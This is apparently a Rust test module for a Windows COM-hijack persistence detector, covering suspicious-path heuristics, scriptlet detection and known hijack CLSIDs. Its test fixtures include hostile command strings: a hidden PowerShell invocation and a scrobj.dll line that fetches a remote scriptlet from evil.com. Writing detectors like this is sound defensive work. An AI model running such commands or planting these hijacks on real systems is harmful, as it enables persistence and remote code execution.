#[cfg(test)]
mod tests {
    use crate::persistence::hijack_auditor::{ComAnomaly, HijackAuditor};

    #[test]
    fn test_hijack_path_heuristics() {
        // Suspicious paths
        assert!(HijackAuditor::is_suspicious_path(
            "C:\\Windows\\Temp\\ghost.dll"
        ));
        assert!(HijackAuditor::is_suspicious_path(
            "C:\\Users\\Public\\malicious.exe"
        ));
        assert!(HijackAuditor::is_suspicious_path(
            "powershell.exe -nop -w hidden"
        ));
        assert!(HijackAuditor::is_suspicious_path("cmd.exe /c calc.exe"));

        // Legitimate paths
        assert!(!HijackAuditor::is_suspicious_path(
            "C:\\Windows\\System32\\ntdll.dll"
        ));
        assert!(!HijackAuditor::is_suspicious_path(
            "C:\\Program Files\\Outrider\\outrider.exe"
        ));
    }

    #[test]
    fn test_scrobj_scriptlet_detection() {
        assert!(HijackAuditor::is_scrobj_scriptlet(
            "C:\\Windows\\System32\\scrobj.dll /s /u /i:http://evil.com/payload.sct"
        ));
        assert!(HijackAuditor::is_scrobj_scriptlet(
            "C:\\Users\\victim\\AppData\\Local\\Temp\\drop.sct"
        ));
        assert!(!HijackAuditor::is_scrobj_scriptlet(
            "C:\\Windows\\System32\\shell32.dll"
        ));
    }

    #[test]
    fn test_known_hijack_target_lookup() {
        assert!(HijackAuditor::is_known_hijack_target(
            "{B5F8350B-0548-48B1-A6EE-88BD00B4A5E7}"
        ));
        assert!(HijackAuditor::is_known_hijack_target(
            "b5f8350b-0548-48b1-a6ee-88bd00b4a5e7"
        ));
        assert!(HijackAuditor::is_known_hijack_target(
            "{F56F6FDD-5346-4584-8349-2E0E970220FD}"
        ));
        assert!(!HijackAuditor::is_known_hijack_target(
            "{00000000-0000-0000-0000-000000000000}"
        ));
    }

    #[test]
    fn test_com_anomaly_struct() {
        let anomaly = ComAnomaly {
            clsid: "{B5F8350B-0548-48B1-A6EE-88BD00B4A5E7}".to_string(),
            subkey: "InprocServer32".to_string(),
            target_path: "C:\\Users\\Public\\payload.dll".to_string(),
            anomaly_type: "User-over-Machine Shadowing",
            is_shadowing_hklm: true,
        };
        assert_eq!(anomaly.subkey, "InprocServer32");
        assert!(anomaly.is_shadowing_hklm);
    }

    #[test]
    fn test_extract_com_executable() {
        assert_eq!(
            HijackAuditor::extract_com_executable(
                r#""C:\Users\vboxuser\AppData\Local\Microsoft\OneDrive\OneDrive.exe" /cci /client=Personal"#
            ),
            r"C:\Users\vboxuser\AppData\Local\Microsoft\OneDrive\OneDrive.exe"
        );
        assert_eq!(
            HijackAuditor::extract_com_executable(r"C:\Windows\System32\svchost.exe -k netsvcs"),
            r"C:\Windows\System32\svchost.exe"
        );
        assert_eq!(
            HijackAuditor::extract_com_executable("mscoree.dll"),
            "mscoree.dll"
        );
    }
}
